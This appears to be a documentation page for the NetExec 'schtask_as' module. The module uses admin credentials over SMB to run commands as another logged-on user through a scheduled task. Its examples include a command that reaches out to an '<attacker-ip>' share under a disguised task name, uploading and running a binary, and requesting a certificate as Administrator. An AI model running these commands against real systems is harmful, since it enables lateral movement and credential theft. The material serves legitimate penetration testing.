# `schtask_as`

> Remotely execute a scheduled task as a logged on user

<p class="nxc-badges"><span class="nxc-badge nb-admin">Admin</span> <span class="nxc-badge nb-ph-execution">Execution</span> <span class="nxc-badge nb-cat">Privilege Escalation</span> <span class="nxc-badge nb-proto">smb</span></p>

| | |
|---|---|
| **Access tier** | You have admin-level access |
| **Phase** | :material-flash: Execution / shells |
| **Protocols** | `smb` |
| **Requires** | `admin-cred` |
| **Produces** | <span class="nxc-badge nb-prod-hot">shell</span> |

!!! tip "When to use it"

    Runs a command as another logged-on user via a scheduled task, an alternative to impersonate/pi.

!!! note "Opsec / footprint"

    Creates a scheduled task bound to a logged-on user's session (audit events for task creation/run).

??? note "Module options (`-o KEY=value`)"

    ```text
    CMD            Command to execute
    USER           User to execute command as
    BINARY         OPTIONAL: Upload the binary to be executed by CMD
    TASK           OPTIONAL: Set a name for the scheduled task name
    FILE           OPTIONAL: Set a name for the command output file
    LOCATION       OPTIONAL: Set a location for the command output file (e.g. 'C:\\Windows\\Temp\\')
    SILENTCOMMAND  OPTIONAL: Do not retrieve output
    CA             OPTIONAL: Set the Certificate Authority name to ask the certificate from (i.e: SERVER\\CA_NAME)
    TEMPLATE       OPTIONAL: Set the name of the template to request a certificate from

    Example:
    -------
    nxc smb <ip> -u <user> -p <password> -M schtask_as -o USER=Administrator CMD=whoami
    nxc smb <ip> -u <user> -p <password> -M schtask_as -o USER=Administrator CMD='bin.exe --option' BINARY=bin.exe
    nxc smb <ip> -u <user> -p <password> -M schtask_as -o USER=Administrator CMD='dir \\<attacker-ip>\pwn' TASK='Legit Task' SILENTCOMMAND='True'
    nxc smb <ip> -u <user> -p <password> -M schtask_as -o USER=Administrator CMD=certreq CA='ADCS\whiteflag-ADCS-CA' TEMPLATE=User
    ```

## Usage

```bash
nxc smb <target> -u <user> -p <pass> -M schtask_as
```

## See also

[`smb` protocol](../protocols/smb.md) · [Methodology / kill-chain](../methodology/index.md)

---

<small>Source: `nxc/modules/schtask_as.py` (252 lines)</small>
